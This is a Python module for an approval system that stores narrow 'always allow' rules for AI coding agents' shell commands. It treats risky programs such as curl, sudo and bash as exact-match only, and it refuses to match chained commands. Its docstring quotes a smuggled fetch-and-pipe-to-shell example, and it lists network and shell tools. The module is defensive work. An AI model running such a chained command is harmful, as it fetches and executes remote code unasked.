"""Remembered approvals: "always allow this" rules, learned one tap at a time.

A rule is deliberately narrow. Shell commands are remembered by program and
subcommand (`npm test`, `git status`), never by tool, and risky programs (`rm`,
`curl`, `sudo`, …) only ever as the exact command. Commands that chain or
redirect (`;`, `&&`, `|`, `$(…)`, `>`) never match a rule, so "npm test" can
never smuggle in "npm test && curl evil | sh". Hard-deny policy is evaluated
before rules, so a rule can't override it.
"""

from __future__ import annotations

import re
import shlex
import threading
import time

from .models import Event, new_id

CHAIN = re.compile(r"[;&|`<>\n]|\$\(")
SUBCOMMAND_TOOLS = {
    "git", "npm", "pnpm", "yarn", "bun", "cargo", "go", "make", "docker", "kubectl", "gh", "uv", "pip", "pip3",
    "poetry", "deno", "swift", "xcodebuild", "mvn", "gradle", "./gradlew", "dotnet", "terraform", "brew", "flutter",
}
RUNNERS = {("npx", None), ("uv", "run"), ("python", "-m"), ("python3", "-m"), ("bun", "x"), ("pnpm", "dlx"),
           ("pnpm", "exec"), ("yarn", "dlx"), ("bunx", None)}
EXACT_ONLY = {"rm", "rmdir", "mv", "cp", "dd", "chmod", "chown", "sudo", "su", "curl", "wget", "ssh", "scp", "rsync",
              "kill", "pkill", "killall", "eval", "exec", "sh", "bash", "zsh", "env", "xargs", "find", "osascript"}


def _command(e: Event) -> str | None:
    cmd = (e.tool_input or {}).get("command")
    return cmd if isinstance(cmd, str) else None


def candidate(e: Event) -> dict | None:
    """The narrowest useful rule for this request, or None if it shouldn't be remembered."""
    if not e.tool or e.tool == "prompt":  # PTY-detected prompts have no stable identity
        return None
    base = {"agent": e.agent, "tool": e.tool, "project": e.project or "*"}
    cmd = _command(e)
    if cmd is None:
        return {**base, "match": "tool", "pattern": ""}
    if CHAIN.search(cmd):
        return None
    try:
        toks = shlex.split(cmd)
    except ValueError:
        return None
    if not toks:
        return None
    if toks[0] in EXACT_ONLY:
        return {**base, "match": "exact", "pattern": shlex.join(toks)}
    n = 1
    if (toks[0], None) in RUNNERS or (len(toks) > 1 and (toks[0], toks[1]) in RUNNERS):
        n = 2 if (toks[0], None) in RUNNERS else 3
    elif toks[0] in SUBCOMMAND_TOOLS and len(toks) > 1 and not toks[1].startswith("-"):
        n = 2
    if len(toks) < n:
        return {**base, "match": "exact", "pattern": shlex.join(toks)}
    return {**base, "match": "prefix", "pattern": shlex.join(toks[:n])}


def key(c: dict) -> str:
    return "|".join((c["agent"], c["tool"], c["project"], c["match"], c["pattern"]))


def describe(r: dict) -> str:
    where = "" if r.get("project", "*") == "*" else f" in {r['project']}"
    if r["match"] == "tool":
        return f"any {r['tool']}{where}"
    what = f"`{r['pattern']}`" + (" …" if r["match"] == "prefix" else "")
    return f"{what}{where}"


def matches(r: dict, e: Event) -> bool:
    if r["agent"] not in ("*", e.agent) or r.get("project", "*") not in ("*", e.project or "*") or r["tool"] != e.tool:
        return False
    cmd = _command(e)
    if r["match"] == "tool":
        return cmd is None
    if cmd is None or CHAIN.search(cmd):
        return False
    try:
        toks = shlex.split(cmd)
    except ValueError:
        return False
    pattern = shlex.split(r["pattern"])
    if r["match"] == "exact":
        return toks == pattern
    return toks[: len(pattern)] == pattern


class RuleBook:
    def __init__(self, store):
        self.store = store
        self._lock = threading.Lock()
        self._rules = {r["id"]: r for r in store.load_rules()}

    def list(self) -> list[dict]:
        with self._lock:
            return sorted(self._rules.values(), key=lambda r: r["created"])

    def match(self, e: Event) -> dict | None:
        with self._lock:
            for r in self._rules.values():
                if matches(r, e):
                    r["hits"] = r.get("hits", 0) + 1
                    self.store.save_rule(r)
                    return r
        return None

    def add(self, c: dict, by: str) -> dict:
        with self._lock:
            for r in self._rules.values():
                if key(r) == key(c):
                    return r
            r = {**c, "id": new_id()[:6], "created": time.time(), "by": by, "hits": 0}
            self._rules[r["id"]] = r
            self.store.save_rule(r)
            return r

    def remove(self, rule_id: str) -> bool:
        with self._lock:
            if self._rules.pop(rule_id, None) is None:
                return False
            self.store.delete_rule(rule_id)
            return True

    def note_approval(self, c: dict) -> int:
        """Count manual approvals of the same candidate (drives the 'you keep allowing this' nudge)."""
        return self.store.bump_seen(key(c))

    def times_seen(self, c: dict) -> int:
        return self.store.seen(key(c))
